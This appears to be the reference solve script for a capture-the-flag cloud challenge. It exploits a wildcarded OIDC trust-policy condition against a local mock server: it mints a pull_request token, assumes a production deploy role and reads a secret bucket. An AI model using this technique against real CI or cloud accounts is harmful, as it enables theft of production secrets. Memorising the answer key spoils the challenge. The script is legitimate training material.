#!/usr/bin/env python3
"""
Reference exploit for release-bot.

Starts the challenge server locally (FLAG + a fixed contributor key
injected via env vars), enumerates the deploy-prod role's trust policy,
notices the StringLike sub condition is wildcarded right after the repo
name (so it matches a pull_request-triggered token, not just a push-to-main
one), mints a pull_request OIDC token, assumes the role, and reads the
prod secret.

Run inside the project venv:
    cd /home/nivriti/L3m0nCTF-finals
    . .venv/bin/activate
    python3 cloud/release-bot/solve/solve.py
"""
import os
import pathlib
import subprocess
import sys
import time

import requests

HERE = pathlib.Path(__file__).parent
SERVER = HERE.parent / "src" / "server.py"
FLAG = (HERE / "FLAG.txt").read_text().strip()
CONTRIB_KEY = "contrib_deadbeefdeadbeefdeadbeefdeadbeef"
BASE = "http://127.0.0.1:8080"


def main():
    env = os.environ.copy()
    env["FLAG"] = FLAG
    env["CONTRIB_KEY"] = CONTRIB_KEY
    proc = subprocess.Popen(
        [sys.executable, str(SERVER)],
        env=env,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )
    try:
        for _ in range(50):
            try:
                requests.get(BASE + "/", timeout=0.2)
                break
            except requests.exceptions.ConnectionError:
                time.sleep(0.1)

        headers = {"X-Api-Key": CONTRIB_KEY}
        roles = requests.get(BASE + "/iam/list-roles", headers=headers).json()["roles"]
        print(f"[*] roles: {roles}")

        policies = {}
        for name in roles:
            r = requests.get(BASE + "/iam/get-role", headers=headers, params={"name": name}).json()
            policies[name] = r
            cond = r["AssumeRolePolicyDocument"]["Statement"][0]["Condition"]
            print(f"[*] {name} trust condition: {cond}")

        # pull_request is the only event we can actually mint a token for
        # (no push/write access) — find the role whose condition a
        # pull_request-triggered sub would actually satisfy.
        r = requests.get(BASE + "/oidc/token", params={"event": "pull_request"})
        token = r.json()["token"]
        print(f"[*] minted pull_request OIDC token: {token[:40]}...")

        import base64, json as _json
        claims = _json.loads(base64.urlsafe_b64decode(token.split(".")[0]))
        print(f"[*] token claims: {claims}")

        target_role = None
        for name, role in policies.items():
            cond = role["AssumeRolePolicyDocument"]["Statement"][0]["Condition"]
            sub_like = cond.get("StringLike", {}).get("token.actions.githubusercontent.com:sub")
            sub_eq = cond.get("StringEquals", {}).get("token.actions.githubusercontent.com:sub")
            if sub_eq is not None:
                print(f"[*] {name}: sub pinned exactly to {sub_eq!r} — our pull_request sub ({claims['sub']!r}) won't match, skipping")
                continue
            if sub_like is not None:
                import fnmatch
                matches = fnmatch.fnmatchcase(claims["sub"], sub_like)
                print(f"[*] {name}: sub StringLike {sub_like!r} vs our sub {claims['sub']!r} -> matches={matches}")
                if matches:
                    target_role = role

        assert target_role is not None, "no role's trust policy accepts our pull_request token"
        role = target_role

        r = requests.post(
            BASE + "/sts/assume-role-with-web-identity",
            json={"role_arn": role["Arn"], "token": token},
        )
        creds = r.json()
        print(f"[*] assume-role response: {creds}")
        session_token = creds["Credentials"]["SessionToken"]

        r = requests.get(
            BASE + "/s3/get-object",
            params={"bucket": "prod-secrets", "key": "flag.txt"},
            headers={"X-Session-Token": session_token},
        )
        result = r.json()
        print(f"[*] s3 get-object (prod-secrets/flag.txt): {result}")

        assert result.get("body") == FLAG, "exploit did not recover the flag"
        print(f"[+] SOLVED — flag: {result['body']}")
    finally:
        proc.terminate()
        proc.wait(timeout=5)


if __name__ == "__main__":
    main()
